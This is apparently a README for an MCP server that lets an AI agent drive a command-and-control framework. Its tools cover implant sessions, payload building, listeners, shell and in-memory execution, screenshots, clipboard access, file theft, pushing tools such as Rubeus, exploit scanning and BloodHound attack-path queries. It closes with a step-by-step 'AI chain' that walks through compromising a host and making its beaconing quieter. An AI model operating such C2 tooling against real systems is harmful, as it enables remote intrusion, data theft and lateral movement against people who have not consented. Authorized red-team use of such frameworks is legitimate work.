# MCP server

`mcp/` exposes the C2 REST API as Model Context Protocol tools, so an AI operator
can drive sessions, listeners, the payload builder, the toolbox and every task type
with the same permissions as the panel (authenticated by `X-API-Key`).

Transport: streamable HTTP on `:8081` at `/mcp` (default) or stdio with `--stdio`.
41 tools are registered in v0.1 (33 C2 tools + 8 HOUND GRAPH tools); `GET /health`
returns the live list as `tool_names` (and its length as `tools`).

## Tools

### Sessions

| Tool | Input | Purpose |
|---|---|---|
| `list_pcs` | — | Compact inventory: total/online/offline count and each PC's name, sid, status, privilege (integrity), user, domain, OS, IP, transport |
| `list_sessions` | — | Full records for every checked-in implant (host, user, integrity, IPs, transport, cadence, online state) |
| `get_session` | `sid` (sid or hostname) | Full record for one session |
| `set_session_cadence` | `sid` (sid or hostname), `sleep`, `jitter?` | Change sleep/jitter; applied on the next beacon |
| `set_session_note` | `sid` (sid or hostname), `note` | Attach or clear the operator note (at most 512 characters; empty clears) |

Every `sid` field also accepts the PC hostname shown by `list_pcs` (exact name or
unique prefix). `run_shell {sid:"WS01", cmd:"whoami /priv"}` is enough — no need
to look up the 32-hex sid first. Ambiguous names return the matching names and
sids; unknown names list the checked-in PCs.

### Tasks

| Tool | Input | Purpose |
|---|---|---|
| `run_command` | `sid` (sid or hostname), `type`, `args?`, `wait?`, `timeout_seconds?` | Queue any supported command; `wait:true` blocks and returns the result |
| `run_shell` | `sid` (sid or hostname), `cmd`, `timeout_seconds?` | Run a `cmd.exe` command and return its output |
| `run_powershell` | `sid` (sid or hostname), `cmd`, `timeout_seconds?` | Run a Windows PowerShell command and return its output |
| `run_mem_exec` | `sid`, `mode` (`powershell`\|`assembly`), `payload`, `args?`, `timeout_seconds?` | Execute a PowerShell script or a .NET assembly inside agent memory; no file is dropped |
| `get_sysinfo` | `sid`, `timeout_seconds?` | Fresh `sysinfo` record, returned as parsed JSON |
| `get_processes` | `sid`, `timeout_seconds?` | Parsed `ps` rows (pid, ppid, user, name, cpu, memory, status); icon cache dropped |
| `exploit_scan` | `sid`, `timeout_seconds?` | Host exploit scanner report: live misconfiguration checks (`CFG-*`) and CVE fixed-build rules, each finding with severity, route (`privesc`\|`lateral`\|`defense`), detail, evidence, a GitHub PoC/reference link (`poc`) and action; waits, default 120 s |
| `screenshot` | `sid`, `monitor?`, `timeout_seconds?` | Screen capture returned as an MCP image block (JPEG); omit `monitor` for all displays |
| `get_clipboard` | `sid`, `timeout_seconds?` | Read the target's clipboard text |
| `set_clipboard` | `sid`, `text`, `timeout_seconds?` | Replace the clipboard text (up to 1 MB) |
| `list_tasks` | `sid?` (sid or hostname), `limit?` | Task history, newest first |
| `get_task` | `task_id` | Status, result, error |
| `wait_task` | `task_id`, `timeout_seconds?` | Block until `done`/`error` or timeout |

`run_command` accepts every type the core validates: `sysinfo`, `whoami`, `pwd`,
`ps`, `env`, `drives`, `netstat`, `exploits`, `screenshot`, `monitors`, `clipboard_get`, `exit`,
`shell`, `powershell`, `exec`, `mem_exec`, `ls`, `lsjson`, `cat`, `cd`, `rm`, `mkdir`, `mv`,
`cp`, `kill`, `download`, `upload`, `reg`, `sleep`, `killdate`, `clipboard_set`,
`push`. Argument shapes are in `docs/API.md`. `push` is a single chunk of a file
push; `push_tool` is the supported way to move a tool to a target. `monitors`
lists the displays and `screenshot {"monitor": N}` captures the indexed one.

The convenience tools (`run_shell`, `run_powershell`, `run_mem_exec`, `get_sysinfo`,
`get_processes`, `exploit_scan`, `screenshot`, `get_clipboard`, `set_clipboard`,
`download_file`, `upload_file`, `list_dir`) queue their task, poll the core every 250 ms and return
the finished result in one call. The agent flushes a task's result on a short
follow-up beacon (150 ms), so a wait is bounded by the agent's sleep, not by a
fixed poll tick.

### Target files and tools

| Tool | Input | Purpose |
|---|---|---|
| `list_dir` | `sid` (sid or hostname), `path?`, `timeout_seconds?` | Structured `lsjson` listing, parsed — no shell |
| `download_file` | `sid`, `path`, `offset?`, `max_bytes?`, `encoding?` (`auto`\|`text`\|`base64`), `timeout_seconds?` | Read a target file in 512 KB `download` chunks and return its bytes |
| `upload_file` | `sid`, `path`, `data`, `encoding?` (`base64`\|`text`), `timeout_seconds?` | Write a target file in 512 KB `upload` chunks and wait for every chunk |
| `list_toolbox` | — | Catalog of tools with artifact, source/ref, license, availability and reason |
| `push_tool` | `sid` (sid or hostname), `tool_id`, `path?`, `timeout_seconds?` | Stream a tool over the live session to the target, wait for every chunk, report the verified on-disk hash |

`download_file` returns `content` as UTF-8 text when the bytes read as text
(`encoding:"auto"`, the default) and as base64 otherwise; force either with
`encoding`. One call reads at most `max_bytes` (default 256 KB, max 2 MB) and
reports `bytes_read`, `next_offset`, `eof`, `truncated` and `sha256`; when
`truncated` is true, call again with `offset: next_offset`. A zero-byte file
returns `bytes_read: 0`, `eof: true`.

`upload_file` takes base64 bytes by default (`encoding:"text"` treats `data` as
plain UTF-8). The first 512 KB chunk truncates/creates the file at offset 0, later
chunks append; each chunk is a separate `upload` task and the call returns
`bytes`, `chunks`, `sha256`, the last agent result and the `task_ids`. Capped at
16 MB; empty files are rejected.

`push_tool` calls `POST /api/sessions/{sid}/push-tool`, which splits the tool's
artifact into 512 KB `push` chunks and queues them in order (cap: 64 MB max,
default destination `C:\ProgramData\rc\tools\<artifact>`; a trailing slash on
`path` appends the artifact name). It then polls the session's tasks until every
chunk settles or `timeout_seconds` (5..1800, default 300) runs out — one failed
chunk fails the call. Result: the `push` object (`tool`, `path`, `size`,
`sha256`, `chunks`, `task_ids`, `first_task`, `last_task`) plus `verified`, the
agent's final on-disk check (`verified <sha256> <N> bytes -> <path>`). Payloads
are built clean, so `build_payload` takes no tool list; the Toolbox rail button
in the panel calls the same route.

### Listeners

| Tool | Input | Purpose |
|---|---|---|
| `list_listeners` | — | Configured listeners with running state |
| `create_listener` | `name`, `kind`, `bind_port`, `bind_host?`, `callback_host?`, `autostart?` | Create and start (`kind` = `tls` or `tcp`) |
| `listener_control` | `listener_id`, `action` (`start`\|`stop`) | Toggle a listener |
| `delete_listener` | `listener_id` | Stop and remove a listener |

`kind=tls` serves the HTTPS beacon **and** WSS on the same port; `kind=tcp` speaks
raw frames.

### Payloads

| Tool | Input | Purpose |
|---|---|---|
| `list_payloads` | — | Built artifacts with tag, endpoints, cadence, size, hash |
| `build_payload` | `name`, `host`, `transports[]`, ports/paths, cadence, `kill_date?`, `tls_verify?`, `hidden_console?`, `password?` | Patch the agent template into a fresh clean artifact |
| `verify_payload_password` | `payload_id`, `password` | Check a password against the stored verifier |
| `delete_payload` | `payload_id` | Remove artifact and row |

`build_payload` takes `host` and `transports` (`["https","wss","tcp"]`) so the
model never has to construct endpoint objects by hand. Per-transport ports default
to 8443 (https/wss) and 4444 (tcp); paths default to `/api/v2/beacon` and `/ws`.
`hidden_console` patches the PE subsystem; `password` replaces the random PSK with
a PBKDF2-derived key and stores only a verifier. Build with a password only if you
have it recorded — the verifier is one-way and there is no recovery. The artifact
is clean: no tool or tool directory is baked in; deliver tools afterwards with
`push_tool`.

### HOUND graph

The HOUND tools read the Active Directory graph served by the original BloodHound
Community Edition through the C2's `/api/hound/*` routes; the MCP server holds no
BloodHound token and never calls BloodHound directly. Every HOUND tool is first
authorized by `POST /api/hound/mcp/authorize` in the core (policy, operator approval,
audit) and only touches graph data when the decision is `allow`. Each accepts an
optional `approval_id` (returned by the authorization gate) and otherwise uses the
same input schema as the table. If BloodHound is unreachable, the tool call returns
an error (`isError: true`) carrying the core's `502 ... BloodHound unavailable: ...`
message; no cached or synthesized graph is returned.

| Tool | Input | Purpose |
|---|---|---|
| `graph_search` | `query?`, `kind?`, `domain?`, `highvalue?`, `limit?` (max 200, default 25), `offset?` | Search the local SharpHound AD graph stored in the C2 by name, SAM account, hostname, UPN or SID; returns object ids, kinds, domain, high-value flag and live client status for computers (joined from C2 sessions) |
| `get_computer_information` | `computer` (name, hostname, FQDN, SAM or id/SID) | Full local SharpHound record for one AD computer: properties, live HOUND Client status/heartbeat, groups, sessions, inbound/outbound relationships, findings |
| `get_user_information` | `user` (display name, SAM, UPN or id/SID) | Full local SharpHound record for one AD user: properties, group memberships, sessions, privilege/control relationships, findings |
| `get_relationship_information` | `object`, `direction?` (`in`\|`out`\|`both`), `rel?`, `limit?` (max 1000, default 200), `offset?` | Paginated relationship edges (`MemberOf`, `HasSession`, `AdminTo`, `GenericAll`, `DCSync`, …) with category, properties, explanation and the other object |
| `graph_path_analysis` | `source`, `target?`, `max_depth?` (1–12, default 6), `limit?` (1–12, default 5) | BloodHound-style abusable paths (computed by the C2 from the BloodHound snapshot) from `source` to `target`, or to nearest high-value / tier-zero objects when `target` is omitted; ranked paths with hop count, score, per-edge explanations and narrative. Explanatory only. **Approval required by default** |
| `get_client_status` | `computer?`, `status?`, `query?`, `limit?` (max 5000), `offset?` | With `computer`: one AD computer's live status (`ACTIVE`, `OFFLINE`, `NOT REGISTERED`, `UNKNOWN`), matched host key, client record. Without it: fleet report with per-status counts, rows and unmatched checked-in clients |
| `get_security_findings` | `severity?`, `kind?`, `subject_id?`, `limit?` (max 500, default 100), `offset?` | Security findings derived from the local SharpHound graph (kerberoastable, AS-REP roastable, unconstrained delegation, DCSync rights, SID history, admin paths to high-value targets) with plain-language explanations. Explanatory only. **Approval required by default** |
| `get_graph_statistics` | - | Object, edge and finding counts, objects by kind, edges by category, top relationships, findings by severity, domains, data source (`SharpHound (local)`) and last-updated time |

Approval and audit flow for HOUND tools:

1. The MCP bridge calls `POST /api/hound/mcp/authorize` with the tool name and
   arguments (without `approval_id`). The core strips `approval_id`, hashes the
   canonical arguments and applies `hg_tool_policy`.
2. Policy allowed without approval → the tool runs; audit decision `allowed`.
3. Policy requires approval and no `approval_id` → the core returns
   `approval_required` with an `approval_id`, a pending row in `hg_approvals` (TTL
   10 minutes) and audit `pending_approval`. Repeating the identical call while it is
   pending returns the same `approval_id` with `reused: true`.
4. Operator approves or rejects in the panel **HOUND GRAPH → MCP** tab (or
   `POST /api/hound/approvals/{id}/decide`, operator JWT only; audit `approved` /
   `rejected`).
5. The call is repeated with the same arguments plus `approval_id`:
   - still pending → `approval_pending` (retry later);
   - approved → consumed once → `allow`, tool runs; audit `allowed`;
   - rejected / wrong tool or arguments / already consumed / expired → `decision:
     denied` (core HTTP 403), audit `denied`.

The tool result in step 3/5-pending is returned to the model as
`{status, tool, approval_id, expires_time, message, how_to_approve}` so it can ask
the operator and repeat the call. Policy changes use `PATCH
/api/hound/mcp/policy/{tool}` (operator JWT only; audit `policy_updated`). Every
decision and operator action is listed by `GET /api/hound/audit`.

### Other

| Tool | Input | Purpose |
|---|---|---|
| `list_events` | `limit?` | Audit trail |
| `server_health` | — | Core reachability, version, session and listener counts |

## Health

`GET /health` on `:8081` (proxied by the panel nginx at `/mcp-health`, shown in the
panel's MCP tab):

```json
{
  "ok": true,
  "service": "strikehound-mcp",
  "version": "0.1.0",
  "tools": 41,
  "tool_names": ["list_pcs", "list_sessions", "...", "graph_search", "get_graph_statistics"]
}
```

`tool_names` is built by the same wrapper that registers each tool, so the list
cannot drift from what the server actually exposes.

## Install bundle

The panel's **MCP** tab (next to Dashboard) shows whether the server is active and
downloads configs from `GET /api/mcp/bundle` (operator auth):

- `strikehound-mcp.json` — generic `mcpServers.strikehound` HTTP entry (Claude Desktop,
  Cursor, any harness that reads `mcpServers`).
- `strikehound-opencode.json` — OpenCode schema (`mcp.strikehound`, `type: "remote"`).
- `strikehound-mcp-stdio.json` — stdio entry that runs
  `docker exec -i strikehound-mcp node dist/index.js --stdio` inside the live container.

None of the files carries a secret: the `strikehound-mcp` container already holds
`C2_API_KEY`, and `:8081` is published on loopback only. The URLs come from
`MCP_PUBLIC_URL` / `C2_PUBLIC_URL` (compose derives them from `BIND_ADDR`).

## Env

`C2_URL` (default `http://127.0.0.1:8080`), `C2_API_KEY` (must equal
`MCP_API_KEY`), `MCP_PORT` (default `8081`). The HTTP JSON body limit is 32 MB so
a 16 MB `upload_file` payload fits.

## OpenCode

```json
{
  "$schema": "https://opencode.ai/config.json",
  "mcp": {
    "strikehound": {
      "type": "remote",
      "url": "http://127.0.0.1:8081/mcp",
      "enabled": true
    }
  }
}
```

## Claude Desktop / generic MCP client

```json
{
  "mcpServers": {
    "strikehound": {
      "type": "http",
      "url": "http://127.0.0.1:8081/mcp"
    }
  }
}
```

## stdio (no container)

```bash
cd mcp
npm ci
npm run build
C2_URL=http://127.0.0.1:8080 C2_API_KEY=<key> node dist/index.js --stdio
```

```json
{
  "mcp": {
    "strikehound": {
      "type": "local",
      "command": ["node", "C:/path/to/C2/mcp/dist/index.js", "--stdio"],
      "environment": { "C2_URL": "http://127.0.0.1:8080", "C2_API_KEY": "<key>" },
      "enabled": true
    }
  }
}
```

Or, without building locally, use the bundle's `strikehound-mcp-stdio.json`:
`docker exec -i strikehound-mcp node dist/index.js --stdio`.

## Example AI chain

1. `server_health` → confirm core is up, note running listeners.
2. `list_pcs` → count, names, online state and privilege per PC.
3. `list_listeners` → if empty, `create_listener {kind:"tls", bind_port:8443, callback_host:"203.0.113.10"}`.
4. `build_payload {name:"lab", host:"203.0.113.10", transports:["https","wss","tcp"]}` → artifact in `/data/payloads`.
5. `list_pcs` until the target checks in; note its name.
6. `run_shell {sid:"WS01", cmd:"whoami /priv"}` → immediate output, no sid lookup.
7. `run_powershell {sid:"WS01", cmd:"Get-Process | Select-Object -First 5"}` → PowerShell output.
8. `get_sysinfo {sid:"WS01"}` → host profile; `get_processes {sid:"WS01"}` → live process table; `exploit_scan {sid:"WS01"}` → escalation and lateral-movement findings for this host.
9. `screenshot {sid:"WS01"}` → the screen comes back as an image block.
10. `download_file {sid:"WS01", path:"C:\\Users\\Public\\notes.txt"}` → text or base64 bytes with sha256.
11. `upload_file {sid:"WS01", path:"C:\\Users\\Public\\run.ps1", data:"Write-Output hi", encoding:"text"}` → chunked write.
12. `list_toolbox` → `push_tool {sid:"WS01", tool_id:"rubeus", path:"C:\\ProgramData\\rc\\tools\\"}` → `verified` hash string confirming the on-disk file. Then run it with `run_command` (`powershell`) or `run_mem_exec` (assembly).
13. `set_session_note {sid:"WS01", note:"staging jump box"}`; `set_session_cadence {sid:"WS01", sleep:30, jitter:40}` → quieter cadence.
14. `list_events` → confirm every step landed in the audit trail.

See `docs/AI-OPERATOR.md` for the full system prompt.
